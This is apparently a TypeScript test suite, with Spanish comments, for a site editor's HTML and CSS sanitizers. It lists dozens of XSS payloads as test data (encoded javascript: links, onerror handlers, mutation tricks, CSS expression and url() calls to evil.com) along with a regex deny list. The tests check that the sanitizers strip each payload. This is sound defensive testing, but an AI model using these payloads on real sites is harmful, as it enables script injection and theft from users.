import assert from "node:assert/strict";
import { describe, it } from "node:test";

import { arbolDeHtml, especialesDe } from "./arbol";
import {
  CSS_COLUMNAS,
  CSS_LANDING,
  CSS_TARJETAS,
  IMAGEN_EJEMPLO,
  LANDING_CAMPANA,
  REJILLA_TARJETAS,
  TABLA,
  TEXTO_COLUMNAS,
} from "./fragmentos";
import { limpiarCss } from "./limpiarCss";
import { limpiarHtml } from "./limpiarHtml";
import { textoAvisos } from "./reglas";

/*
 * BATERÍA XSS (tanda 27, tarea 4, punto 9). Corre en CI con el resto de pruebas. Cada ataque tiene
 * que salir LIMPIO, y los fragmentos legítimos tienen que CONSERVARSE. Si alguien afloja una regla
 * de `reglas.ts`, esto se pone en rojo.
 */

/** Nada de lo que ejecuta código o carga algo de fuera puede quedar en la salida. */
const PROHIBIDO = [
  /<script/i,
  /<iframe/i,
  /<object/i,
  /<embed/i,
  /<svg/i,
  /<math/i,
  /<style/i,
  /<link/i,
  /<meta/i,
  /<base/i,
  /<form/i,
  /<input/i,
  /<button/i,
  /<h1/i,
  /\son[a-z]+\s*=/i,
  /javascript:/i,
  /vbscript:/i,
  /data:/i,
  /expression\s*\(/i,
  /evil/i,
  /target=/i,
];

const ATAQUES_HTML: Record<string, string> = {
  script: "<p>hola</p><script>alert(1)</script>",
  "script en mayúsculas": "<SCRIPT SRC=https://evil.com/x.js></SCRIPT>",
  "img onerror": '<img src=x onerror="alert(1)">',
  "img onerror con src nuestro": `<img src="${IMAGEN_EJEMPLO}" alt="x" onerror="alert(1)">`,
  "svg onload": "<svg onload=alert(1)><circle r=10 /></svg>",
  "svg con script": "<svg><script>alert(1)</script></svg>",
  "javascript:": '<a href="javascript:alert(1)">x</a>',
  "javascript: con entidades": '<a href="&#106;&#97;vascript:alert(1)">x</a>',
  "javascript: con tabulador": '<a href="java&#x09;script:alert(1)">x</a>',
  "javascript: en mayúsculas y espacios": '<a href="  JaVaScRiPt:alert(1)">x</a>',
  "javascript: en hexadecimal sin punto y coma":
    '<a href="&#x6A&#x61&#x76&#x61script:alert(1)">x</a>',
  "data: en enlace": '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>',
  "vbscript:": '<a href="vbscript:msgbox(1)">x</a>',
  "enlace relativo de protocolo": '<a href="//evil.com/">x</a>',
  "http sin cifrar": '<a href="http://evil.com/">x</a>',
  target: '<a href="https://example.org" target="_blank">x</a>',
  iframe: '<iframe src="https://evil.com"></iframe>',
  object: '<object data="https://evil.com/x.swf"></object>',
  embed: '<embed src="https://evil.com/x.swf">',
  formulario: '<form action="https://evil.com"><input name="a"><button>Enviar</button></form>',
  link: '<link rel="stylesheet" href="https://evil.com/x.css">',
  meta: '<meta http-equiv="refresh" content="0;url=https://evil.com">',
  base: '<base href="https://evil.com/">',
  "style dentro del HTML": "<style>body{display:none}</style><p>x</p>",
  "style en línea con url externo":
    '<div style="background-image:url(https://evil.com/x.png)">x</div>',
  "style con expression": '<div style="width:expression(alert(1))">x</div>',
  "style con behavior": '<div style="behavior:url(https://evil.com/x.htc)">x</div>',
  "style que tapa la web": '<div style="position:fixed;z-index:99999;top:0">x</div>',
  "style con escape": '<div style="color:\\72 ed;background:u\\72l(https://evil.com)">x</div>',
  "mutación noscript":
    '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></p></noscript>',
  "mutación textarea": "<textarea></textarea><img src=x onerror=alert(1)></textarea>",
  "math con enlace": '<math><mi xlink:href="javascript:alert(1)">x</mi></math>',
  "template con script": "<template><script>alert(1)</script></template>",
  comentario: "<!--<script>alert(1)</script>--><p>x</p>",
  "comentario condicional": "<!--[if IE]><script>alert(1)</script><![endif]-->",
  cdata: "<![CDATA[<script>alert(1)</script>]]>",
  "imagen de otro dominio": '<img src="https://evil.com/a.png" alt="x">',
  "srcset con otro dominio": `<img src="${IMAGEN_EJEMPLO}" alt="x" srcset="https://evil.com/a.png 2x">`,
  "imagen data:": '<img src="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=" alt="x">',
  "picture con source de fuera": '<picture><source srcset="https://evil.com/a.webp"></picture>',
  "rotura del contenedor": "</div></section></main><h1>Falso</h1><p>x</p>",
  "cierre de etiquetas": "<p>x</p></p></div></body></html><script>alert(1)</script>",
  "atributo sin comillas con evento": "<p class=a onmouseover=alert(1)>x</p>",
  "evento en mayúsculas": "<p ONCLICK=alert(1)>x</p>",
  "id reservado": '<div id="pt-pagina-1">x</div>',
  "etiqueta especial mal escrita": '<pt-formulari tipo="contacto"></pt-formulari>',
  "etiqueta especial con atributo malo":
    '<pt-formulario tipo="contacto" onclick="alert(1)"></pt-formulario>',
  "youtube con id malo": '<pt-youtube id="javascript:alert(1)"></pt-youtube>',
  "whatsapp sin texto": "<pt-boton-whatsapp></pt-boton-whatsapp>",
  "h1 propio": "<h1>Otro título</h1>",
};

describe("batería XSS del HTML", () => {
  for (const [nombre, ataque] of Object.entries(ATAQUES_HTML)) {
    it(`sale limpio: ${nombre}`, () => {
      const { html } = limpiarHtml(ataque);
      for (const patron of PROHIBIDO)
        assert.doesNotMatch(html, patron, `quedó ${patron} en: ${html}`);
      // Idempotente: limpiar lo limpio no cambia nada.
      assert.equal(limpiarHtml(html).html, html);
    });
  }

  it("las entidades se quedan como texto, nunca como etiqueta", () => {
    const { html } = limpiarHtml("<p>&lt;script&gt;alert(1)&lt;/script&gt;</p>");
    assert.doesNotMatch(html, /<script/i);
    assert.match(html, /&lt;script&gt;/);
  });

  it("cada cosa quitada deja su aviso con el motivo", () => {
    const { avisos } = limpiarHtml(
      '<script>x</script><img src=x onerror=alert(1)><a href="javascript:x">y</a>',
    );
    const texto = textoAvisos(avisos);
    assert.match(texto, /Se ha quitado: <script> — no se permite JavaScript/);
    assert.match(texto, /atributo «onerror» en <img> — los eventos/);
    assert.match(texto, /enlace «javascript:x»/);
  });

  it("rel=noopener en los enlaces externos, no en los internos", () => {
    const { html } = limpiarHtml(
      '<a href="https://example.org">a</a><a href="/contactanos/">b</a>',
    );
    assert.match(html, /<a href="https:\/\/example.org" rel="noopener">/);
    assert.match(html, /<a href="\/contactanos\/">/);
  });

  it("una imagen sin alt se pinta como decorativa y avisa", () => {
    const { html, avisos } = limpiarHtml(`<img src="${IMAGEN_EJEMPLO}">`);
    assert.match(html, /alt=""/);
    assert.match(textoAvisos(avisos), /no tiene alt/);
  });

  it("quitar una etiqueta no estropea el cierre de la siguiente", () => {
    assert.equal(
      limpiarHtml('<div><pt-youtube id="x">texto</pt-youtube><p>sigue</p></div>').html,
      "<div><p>sigue</p></div>",
    );
    assert.equal(
      limpiarHtml('<section><img src="https://evil.com/a.png"><p>sigue</p></section>').html,
      "<section><p>sigue</p></section>",
    );
  });

  it("la rotura del contenedor no deja cierres sueltos ni un h1", () => {
    const { html } = limpiarHtml("</div></section></main><h1>Falso</h1><p>x</p>");
    assert.equal(html, "Falso<p>x</p>");
  });
});

const ATAQUES_CSS: Record<string, string> = {
  "@import": '@import url("https://evil.com/x.css"); .a{color:red}',
  "@font-face externo": "@font-face{font-family:x;src:url(https://evil.com/f.woff2)} .a{color:red}",
  body: "body{display:none} .a{color:red}",
  html: "html{filter:invert(1)} .a{color:red}",
  ":root": ":root{--color-marca:lime} .a{color:red}",
  "html dentro de una lista": ".a, html .b {color:red}",
  "combinador inicial": "~ .x{display:none} + p{color:red} .a{color:red}",
  "url externo": ".a{background:url(https://evil.com/x.png)}",
  "url javascript": '.a{background:url("javascript:alert(1)")}',
  "url data": ".a{background-image:url(data:image/svg+xml;base64,AAAA)}",
  "url escondido con escape": ".a{background:u\\72l(https://evil.com/x.png)}",
  expression: ".a{width:expression(alert(1))}",
  behavior: ".a{behavior:url(https://evil.com/x.htc)}",
  "-moz-binding": ".a{-moz-binding:url(https://evil.com/x.xml#x)}",
  "position fixed": ".a{position:fixed;top:0;left:0}",
  "z-index alto": ".a{z-index:9999;position:relative}",
  "cierre de style": '.a{content:"</style><script>alert(1)</script>"}',
  "cierre de style en selector": ".a</style><script>alert(1)</script>{color:red}",
  "image-set": '.a{background:image-set("https://evil.com/x.png" 1x)}',
  "variable con url": ".a{--fondo:url(https://evil.com/x.png);background:var(--fondo)}",
  "@layer": "@layer base{.a{color:red}}",
  "error de sintaxis": ".a{color:red",
};

describe("batería XSS del CSS", () => {
  for (const [nombre, ataque] of Object.entries(ATAQUES_CSS)) {
    it(`sale limpio: ${nombre}`, () => {
      const { css } = limpiarCss(ataque, { ambito: "#pt-prueba" });
      assert.doesNotMatch(css, /@import|@font-face|@layer/i);
      assert.doesNotMatch(css, /evil|javascript|expression|behavior|binding|data:/i);
      assert.doesNotMatch(css, /<\/style|<script/i);
      assert.doesNotMatch(css, /position\s*:\s*fixed/i);
      assert.doesNotMatch(css, /z-index\s*:\s*9999/);
      assert.doesNotMatch(css, /(^|[}\s,])(html|body|:root)\b/);
      // Toda regla queda dentro del contenedor.
      for (const sel of css.match(/(^|})\s*([^{}@]+)\{/g) ?? []) {
        const s = sel
          .replace(/^}?\s*/, "")
          .replace(/\{$/, "")
          .trim();
        if (/^(from|to|\d)/.test(s)) continue;
        for (const parte of s.split(","))
          assert.match(parte.trim(), /^#pt-prueba[\s.#:[]/, `selector fuera: ${parte}`);
      }
    });
  }

  it("prefija y conserva @media", () => {
    const { css } = limpiarCss("@media (max-width: 600px){.a{color:red}} .b, .c > p{margin:0}", {
      ambito: "#pt-x",
    });
    assert.match(css, /@media \(max-width: 600px\)\s*\{\s*#pt-x \.a\s*\{/);
    assert.match(css, /#pt-x \.b,\s*#pt-x \.c > p/);
  });

  it("escala los px como el resto de la web (#499)", () => {
    const { css } = limpiarCss(".a{padding:16px 0}", { ambito: "#pt-x" });
    assert.match(css, /padding:\s*calc\(16 \* var\(--escala-px, 1px\)\) 0/);
  });

  it("encierra el nombre de las animaciones", () => {
    const { css } = limpiarCss(
      "@keyframes sube{from{opacity:0}to{opacity:1}} .a{animation:sube 1s}",
      {
        ambito: "#pt-x",
      },
    );
    assert.match(css, /@keyframes pt-x-sube/);
    assert.match(css, /animation:\s*pt-x-sube 1s/);
  });

  it("acepta url() de «Fotos y archivos» y las variables del sitio", () => {
    const { css, avisos } = limpiarCss(
      `.a{background:url("${IMAGEN_EJEMPLO}");color:var(--color-marca);gap:var(--espacio-interno)}`,
    );
    assert.equal(avisos.length, 0, textoAvisos(avisos));
    assert.match(css, /ejemplo-maquina\.webp/);
  });

  it("un error de sintaxis se avisa con la línea", () => {
    const { css, avisos } = limpiarCss(".a{color:red");
    assert.equal(css, "");
    assert.match(textoAvisos(avisos), /error de sintaxis en la línea 1/);
  });
});

describe("fragmentos legítimos: se conservan", () => {
  const casos: [string, string, string][] = [
    ["rejilla de 3 tarjetas", REJILLA_TARJETAS, CSS_TARJETAS],
    ["tabla", TABLA, ""],
    ["landing de campaña con formulario", LANDING_CAMPANA, CSS_LANDING],
    ["texto a dos columnas", TEXTO_COLUMNAS, CSS_COLUMNAS],
  ];
  for (const [nombre, html, css] of casos) {
    it(nombre, () => {
      const h = limpiarHtml(html);
      assert.equal(h.avisos.length, 0, textoAvisos(h.avisos));
      const c = limpiarCss(css, { ambito: "#pt-x" });
      assert.equal(c.avisos.length, 0, textoAvisos(c.avisos));
      // Mismas etiquetas que el original, en el mismo orden.
      const etiquetas = (s: string) => (s.match(/<([a-z][\w-]*)/g) ?? []).join(" ");
      assert.equal(etiquetas(h.html), etiquetas(html));
    });
  }

  it("la landing lleva sus tres etiquetas especiales, también dentro de columnas", () => {
    const especiales = especialesDe(arbolDeHtml(limpiarHtml(LANDING_CAMPANA).html));
    assert.deepEqual(
      especiales.map((e) => e.etiqueta),
      ["pt-boton-whatsapp", "pt-youtube", "pt-formulario"],
    );
  });

  it("<pt-widget> conserva su nombre y llega al árbol como etiqueta especial (tanda 28, t2)", () => {
    const limpio = limpiarHtml('<section><pt-widget nombre="cuenta-atras"></pt-widget></section>');
    assert.deepEqual(limpio.avisos, []);
    assert.match(limpio.html, /<pt-widget nombre="cuenta-atras"><\/pt-widget>/);
    assert.deepEqual(especialesDe(arbolDeHtml(limpio.html)), [
      { etiqueta: "pt-widget", nombre: "cuenta-atras" },
    ]);
    // Sin nombre válido, la etiqueta se quita y se avisa.
    assert.ok(limpiarHtml('<pt-widget nombre="Mal Nombre"></pt-widget>').avisos.length > 0);
  });

  it("la tabla conserva sus cabeceras con scope", () => {
    assert.match(limpiarHtml(TABLA).html, /<th scope="col">Día<\/th>/);
  });
});

describe("el árbol que pinta React solo deja pasar la lista blanca", () => {
  it("aunque reciba HTML sin limpiar", () => {
    const arbol = arbolDeHtml(
      '<div onclick="x" class="a"><script>alert(1)</script><p>ok</p></div>',
    );
    assert.deepEqual(arbol, [
      {
        tipo: "elemento",
        etiqueta: "div",
        atributos: { class: "a" },
        hijos: [
          {
            tipo: "elemento",
            etiqueta: "p",
            atributos: {},
            hijos: [{ tipo: "texto", texto: "ok" }],
          },
        ],
      },
    ]);
  });
});

describe("la guía del editor ofrece las mismas plantillas que se prueban aquí", () => {
  it("cada fragmento está tal cual en docs/guia-editor.md", async () => {
    const fs = await import("node:fs");
    const guia = fs.readFileSync(new URL("../../../docs/guia-editor.md", import.meta.url), "utf8");
    for (const f of [
      TEXTO_COLUMNAS,
      CSS_COLUMNAS,
      REJILLA_TARJETAS,
      CSS_TARJETAS,
      LANDING_CAMPANA,
      CSS_LANDING,
      TABLA,
    ])
      assert.ok(guia.includes(f), f.slice(0, 60));
  });
});
